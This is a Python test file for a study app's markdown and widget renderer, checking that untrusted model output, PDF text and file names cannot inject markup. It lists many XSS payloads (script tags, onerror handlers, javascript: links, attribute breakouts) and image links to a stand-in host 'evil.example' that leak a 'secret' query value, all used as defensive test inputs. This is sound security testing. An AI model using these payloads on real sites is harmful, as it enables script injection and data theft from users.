"""Model output, PDF text and file names are untrusted. The real frontend renderer must never turn them into
markup beyond a small allow-list. Runs the shipped JS in node (skipped when node is not installed)."""
from __future__ import annotations

import json
import re
import shutil
import subprocess
from html.parser import HTMLParser
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[2]
ASSETS = ROOT / "frontend" / "assets"
NODE = shutil.which("node")
needs_node = pytest.mark.skipif(NODE is None, reason="node not installed")

PAYLOADS = [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg/onload=alert(1)>",
    "<iframe srcdoc='<script>alert(1)</script>'></iframe>",
    '"><img src=x onerror=alert(1)>',
    "' onmouseover='alert(1)",
    "&lt;img src=x onerror=alert(1)&gt; <b onclick=alert(1)>x</b>",
    "<a href=\"javascript:alert(1)\">x</a>",
    "</div></body><script>alert(1)</script>",
]
MARKDOWN = [
    "[x](javascript:alert(1))", "[x](JaVaScRiPt:alert(1))", "[x](data:text/html,<script>alert(1)</script>)",
    "[x](vbscript:msgbox(1))", "[x](//evil.example/a)", "[x](http://evil.example/a)",
    '[x](https://evil.example/"onmouseover="alert(1))', "[x](https://evil.example/'onmouseover='alert(1))",
    "[\"><img src=x onerror=alert(1)>](https://evil.example/)", "[x](https://a.example/__b__/*c*/~~d~~)",
    "[x](https://a.example/![y](z))", "![x](https://evil.example/?q=secret)", "![\"onerror=alert(1)](x)",
    "[![x](https://evil.example/p.png)](https://evil.example/)", "$\"><img src=x onerror=alert(1)>$",
    "$$\"><script>alert(1)</script>$$", "\\(\\href{javascript:alert(1)}{x}\\)", "`<img src=x onerror=alert(1)>`",
    "```html\n<script>alert(1)</script>\n```", "```\"><script>\nx\n```", "| <img src=x onerror=alert(1)> | b |\n|---|---|\n| <script>1</script> | ' |",
    "- [x] <img src=x onerror=alert(1)>", "> <script>alert(1)</script>", "# <img src=x onerror=alert(1)>",
    "**<b onclick=alert(1)>**", "***[x](https://a.example/**\"**)***", "<style>*{display:none}</style>",
]

# tag -> attributes the renderer may emit
_COMMON = {"class", "data-tex", "data-display", "style", "aria-label", "aria-hidden", "aria-live", "aria-expanded", "role", "title",
           "type", "hidden", "data-qid", "tabindex", "placeholder", "rows", "min", "max", "value"}
ALLOWED_TAGS = {"div", "span", "p", "h1", "h2", "h3", "h4", "ul", "ol", "li", "strong", "em", "del", "code", "pre", "blockquote",
                "hr", "table", "thead", "tbody", "tr", "th", "td", "a", "button", "input", "textarea", "small", "b"}


class Audit(HTMLParser):
    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.bad: list[str] = []
        self.links: list[str] = []

    def handle_starttag(self, tag, attrs):
        if tag not in ALLOWED_TAGS:
            self.bad.append(f"<{tag}>")
        for name, value in attrs:
            if tag == "a" and name in ("href", "target", "rel"):
                if name == "href":
                    self.links.append(value or "")
                continue
            if name not in _COMMON or (name == "style" and not re.fullmatch(r"--mm-depth:\d+", value or "")):
                self.bad.append(f"<{tag} {name}={value!r}>")
        if tag == "a" and ("rel", "noopener noreferrer") not in attrs:
            self.bad.append("<a> without rel")


def _audit(html: str) -> Audit:
    a = Audit()
    a.feed(html)
    a.close()
    return a


def _render(markdown=(), artifacts=()):
    r = subprocess.run([NODE, str(Path(__file__).with_name("render_harness.js")), str(ASSETS / "app.js"),
                        str(ASSETS / "artifact-inline.js")], input=json.dumps({"markdown": list(markdown), "artifacts": list(artifacts)}),
                       capture_output=True, text=True, timeout=60)
    assert r.returncode == 0, r.stderr[-800:]
    return json.loads(r.stdout)


def test_the_audit_itself_catches_markup():
    assert _audit("<p><img src=x onerror=alert(1)></p>").bad and _audit('<p onclick="x">a</p>').bad


@needs_node
def test_markdown_never_produces_foreign_markup():
    cases = PAYLOADS + MARKDOWN + [f"{w}{p}{w}" for p in PAYLOADS for w in ("**", "*", "__", "~~", "`", "$", "$$")]
    for src, html in zip(cases, _render(cases)["markdown"]):
        a = _audit(html)
        assert a.bad == [], f"{src!r} -> {html}"
        assert all(link.startswith("https://") for link in a.links), f"{src!r} -> {a.links}"


@needs_node
def test_markdown_still_renders_normal_text():
    html = _render(["# T\n\n**b** and [site](https://example.com/a) `x<y`"])["markdown"][0]
    assert "<strong>b</strong>" in html and 'href="https://example.com/a"' in html and "x&lt;y" in html


@needs_node
def test_markdown_never_loads_a_remote_image():
    """An image URL is the classic zero-click way to leak chat text; the renderer must not emit one."""
    for html in _render(["![a](https://evil.example/?d=secret)", "x ![](https://evil.example/p.gif) y"])["markdown"]:
        assert "<img" not in html and "blocked" in html


@needs_node
@pytest.mark.parametrize("p", PAYLOADS)
def test_artifact_widgets_escape_model_text(p):
    q = {"question": p, "options": {"A": p, "B": "b", "C": "c", "D": "d"}, "correct": "A", "explanation": p, "topic": p}
    arts = [
        {"kind": "quizzes", "data": {"questions": [q]}},
        {"kind": "exams", "data": {"subject": p, "questions": [{"id": p, "type": "mcq", "question": p, "topic": p, "options": [p, p], "answer_index": 0},
                                                              {"id": "q2", "type": "short", "question": p, "topic": p}]}},
        {"kind": "flashcards", "data": {"cards": [{"front": p, "back": p, "topic": p}]}},
        {"kind": "cheatsheets", "data": {"markdown": p}}, {"kind": "plans", "data": {"plan": p}},
        {"kind": "summaries", "data": {"summaries": {p: p}}},                                    # key = PDF file name
        {"kind": "mindmaps", "data": {"root": {"label": p, "children": [{"label": p, "children": []}]}}},
        {"kind": "predictions", "data": {"patterns": [p, {"label": p}], "predicted_questions": [p, {"question": p, "reason": p}]}},
        {"kind": "teachbacks", "data": {"session_id": "s", "concept": p, "opening": p}},
        {"kind": "progress", "data": {"overall": {"total_attempts": p, "overall_accuracy": p, "streak_days": p},
                                      "weakest": [{"topic": p, "subject": p, "accuracy": p}], "activity": [{"label": p, "count": p, "metric": p}]}},
    ]
    for art, res in zip(arts, _render(artifacts=arts)["artifacts"]):
        assert res["ok"] is True, art["kind"]
        assert _audit(res["html"]).bad == [], art["kind"]


@needs_node
def test_artifact_widgets_survive_wrongly_typed_data():
    junk = [None, 5, "x", [], {}, [None], [5], {"a": 1}]
    keys = ("questions", "cards", "markdown", "plan", "summaries", "root", "patterns", "predicted_questions", "opening")
    kinds = ("quizzes", "exams", "flashcards", "cheatsheets", "plans", "summaries", "mindmaps", "predictions", "teachbacks", "progress", "nope")
    arts = [{"kind": k, "data": {key: j for key in keys}} for k in kinds for j in junk]
    for res in _render(artifacts=arts)["artifacts"]:
        assert res["ok"] in (True, False) and _audit(res["html"]).bad == []


def test_pinned_cdn_scripts_have_integrity():
    src = (ASSETS / "app.js").read_text()
    body = src[src.index("function loadHljs()"):src.index("const hlQueue")]
    assert body.count(".integrity = \"sha384-") == body.count('crossOrigin = "anonymous"') == 2      # script and theme
